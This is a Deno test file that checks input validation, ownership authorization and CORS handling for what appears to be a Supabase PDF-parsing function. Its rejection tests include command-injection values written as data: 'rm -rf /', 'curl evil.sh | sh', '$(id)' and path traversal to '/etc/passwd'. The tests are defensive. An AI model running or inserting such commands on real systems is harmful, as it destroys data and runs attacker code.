// Run with: deno test supabase/functions/trigger-parser/validation_test.ts
// Uses a tiny local assert so the test needs no network imports.

import {
  classifyRequestParseError,
  corsHeaders,
  enhancerConsentFromBook,
  isAuthorizedDispatch,
  isOriginAllowed,
  isUuid,
  isValidStoragePath,
  parseAllowedOrigins,
  parseDispatchRequest,
  pdfUrlMatchesPath,
  storagePathOwner,
} from "./validation.ts";

function assert(cond: unknown, msg = "assertion failed"): asserts cond {
  if (!cond) throw new Error(msg);
}
function assertEquals(a: unknown, b: unknown) {
  const sa = JSON.stringify(a);
  const sb = JSON.stringify(b);
  if (sa !== sb) throw new Error(`expected ${sb}, got ${sa}`);
}

const USER = "11111111-2222-4333-8444-555555555555";
const OTHER = "99999999-8888-4777-8666-555555555555";
const BOOK = "aaaaaaaa-bbbb-4ccc-8ddd-eeeeeeeeeeee";
const FILE = "0f0f0f0f-1e1e-4d2d-8c3c-4b4b4b4b4b4b";
const PATH = `${USER}/my-great-book_${FILE}.pdf`;
const URL_FOR = (p: string) =>
  `https://example.supabase.co/storage/v1/object/public/raw_pdfs/${p}`;

Deno.test("isUuid accepts only lowercase canonical UUIDs", () => {
  assert(isUuid(USER));
  assert(!isUuid(BOOK.toUpperCase()));
  assert(!isUuid(`${USER}\n`));
  assert(!isUuid(`${USER}; rm -rf /`));
  assert(!isUuid(""));
  assert(!isUuid(123));
  assert(!isUuid(null));
});

Deno.test("isValidStoragePath accepts editor-generated paths", () => {
  assert(isValidStoragePath(PATH));
  assert(isValidStoragePath(`${USER}/ebook_${FILE}.PDF`));
  assert(isValidStoragePath(`${USER}/a1-b2-c3_${FILE}.pdf`));
});

Deno.test("isValidStoragePath rejects traversal and injection", () => {
  const bad = [
    "",
    `/${PATH}`,
    `${USER}/../${OTHER}/x_${FILE}.pdf`,
    `${USER}/x_${FILE}.pdf; curl evil.sh | sh`,
    `${USER}/x_${FILE}.pdf"`,
    `${USER}/$(id)_${FILE}.pdf`,
    `${USER}/x_${FILE}.pdf\n`,
    `${USER}/x_${FILE}.pdf?download=1`,
    `${USER}/-x_${FILE}.pdf`,
    `${USER}/x--y_${FILE}.pdf`,
    `${USER}/X_${FILE}.pdf`,
    `${USER}/x_${FILE}.exe`,
    `${USER}\\x_${FILE}.pdf`,
    `${USER}/sub/x_${FILE}.pdf`,
    `not-a-uuid/x_${FILE}.pdf`,
    `${USER}/${"a".repeat(600)}_${FILE}.pdf`,
  ];
  for (const p of bad) assert(!isValidStoragePath(p), `accepted: ${p}`);
  assert(!isValidStoragePath(42));
});

Deno.test("storagePathOwner returns first segment", () => {
  assertEquals(storagePathOwner(PATH), USER);
  assertEquals(storagePathOwner("../etc/passwd"), null);
});

Deno.test("pdfUrlMatchesPath", () => {
  assert(pdfUrlMatchesPath(URL_FOR(PATH), PATH));
  assert(pdfUrlMatchesPath(`${URL_FOR(PATH)}?t=1`, PATH));
  const other = `${OTHER}/my-great-book_${FILE}.pdf`;
  assert(!pdfUrlMatchesPath(URL_FOR(other), PATH));
  assert(!pdfUrlMatchesPath(URL_FOR(PATH), other));
  assert(!pdfUrlMatchesPath(null, PATH));
  // Must match the whole object name, not just its tail.
  assert(!pdfUrlMatchesPath(URL_FOR(`${USER}/x-my-great-book_${FILE}.pdf`), PATH));
});

Deno.test("parseDispatchRequest", () => {
  assertEquals(parseDispatchRequest({ book_id: BOOK, storage_path: PATH }), {
    bookId: BOOK,
    storagePath: PATH,
  });
  assertEquals(parseDispatchRequest({ book_id: BOOK }), null);
  assertEquals(parseDispatchRequest({ record: { id: BOOK } }), null);
  assertEquals(parseDispatchRequest([BOOK, PATH]), null);
  assertEquals(parseDispatchRequest(null), null);
  assertEquals(
    parseDispatchRequest({ book_id: `${BOOK}"`, storage_path: PATH }),
    null,
  );
});

Deno.test("isAuthorizedDispatch enforces ownership", () => {
  const req = { bookId: BOOK, storagePath: PATH };
  const book = { id: BOOK, owner_id: USER, original_pdf_url: URL_FOR(PATH) };
  assert(isAuthorizedDispatch(USER, req, book));
  // Another user's request (e.g. via a published book visible through RLS).
  assert(!isAuthorizedDispatch(OTHER, req, book));
  // Book owned by someone else.
  assert(!isAuthorizedDispatch(USER, req, { ...book, owner_id: OTHER }));
  // Path in another user's folder, even if the book row was edited to point there.
  const foreign = `${OTHER}/stolen_${FILE}.pdf`;
  assert(
    !isAuthorizedDispatch(USER, { bookId: BOOK, storagePath: foreign }, {
      ...book,
      original_pdf_url: URL_FOR(foreign),
    }),
  );
  // Path not referenced by the book.
  assert(!isAuthorizedDispatch(USER, req, { ...book, original_pdf_url: "" }));
  // Mismatched book id / missing book.
  assert(!isAuthorizedDispatch(USER, req, { ...book, id: OTHER }));
  assert(!isAuthorizedDispatch(USER, req, null));
});

Deno.test("CORS origin handling", () => {
  assertEquals(parseAllowedOrigins(undefined), []);
  assertEquals(
    parseAllowedOrigins(" https://a.example.com/ , *, https://b.example.com"),
    ["https://a.example.com", "https://b.example.com"],
  );
  // Default: local dev only.
  assert(isOriginAllowed("http://localhost:5173", []));
  assert(isOriginAllowed("http://127.0.0.1:8080", []));
  assert(!isOriginAllowed("https://evil.example", []));
  assert(!isOriginAllowed("http://localhost.evil.example", []));
  assert(!isOriginAllowed(null, []));
  // Configured list: exact match only.
  const allowed = ["https://admin.example.com"];
  assert(isOriginAllowed("https://admin.example.com", allowed));
  assert(!isOriginAllowed("https://admin.example.com.evil.example", allowed));
  assert(!isOriginAllowed("http://localhost:3000", allowed));
  assertEquals(
    corsHeaders("https://admin.example.com", allowed)[
      "Access-Control-Allow-Origin"
    ],
    "https://admin.example.com",
  );
  assertEquals(
    corsHeaders("https://evil.example", allowed)["Access-Control-Allow-Origin"],
    undefined,
  );
});

Deno.test("classifyRequestParseError maps request_parse SQLSTATEs", () => {
  assertEquals(classifyRequestParseError("PT429"), "rate_limited");
  assertEquals(classifyRequestParseError("PT404"), "not_found");
  assertEquals(classifyRequestParseError("PT401"), "unauthorized");
  assertEquals(classifyRequestParseError("42501"), "unauthorized");
  assertEquals(classifyRequestParseError("XX000"), "error");
  assertEquals(classifyRequestParseError(undefined), "error");
  assertEquals(classifyRequestParseError(null), "error");
});

Deno.test("enhancerConsentFromBook is true only for a boolean true", () => {
  assertEquals(enhancerConsentFromBook({ enhancer_consent: true }), true);
  for (const value of [false, null, undefined, "true", 1, {}, []]) {
    assertEquals(enhancerConsentFromBook({ enhancer_consent: value }), false);
  }
  assertEquals(enhancerConsentFromBook(null), false);
  assertEquals(enhancerConsentFromBook(undefined), false);
});
